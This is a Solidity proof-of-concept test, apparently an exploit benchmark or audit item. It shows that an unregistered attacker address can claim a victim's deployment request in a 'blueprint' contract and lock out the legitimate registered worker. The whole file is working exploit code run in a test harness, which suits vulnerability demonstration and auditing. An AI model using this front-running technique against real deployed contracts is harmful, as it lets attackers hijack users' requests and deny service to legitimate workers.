// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L12_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xC0FFEE);

    function _createDeployment(address user, bytes32 pid, string memory proposal, string memory url)
        internal
        returns (bytes32 req)
    {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: legitimate worker can submit a fresh request.
        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 req1 = _createDeployment(USER, pid1, "proposal1", "https://example.com");

        vm.prank(WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "baseline submit failed");

        // Victim creates a second request; unregistered attacker immediately claims it.
        bytes32 pid2 = bytes32(uint256(0x1002));
        bytes32 req2 = _createDeployment(USER, pid2, "proposal2", "https://example.com");

        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker unexpectedly registered");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker was not assigned");

        // Legitimate worker is now blocked from claiming the request.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }
}
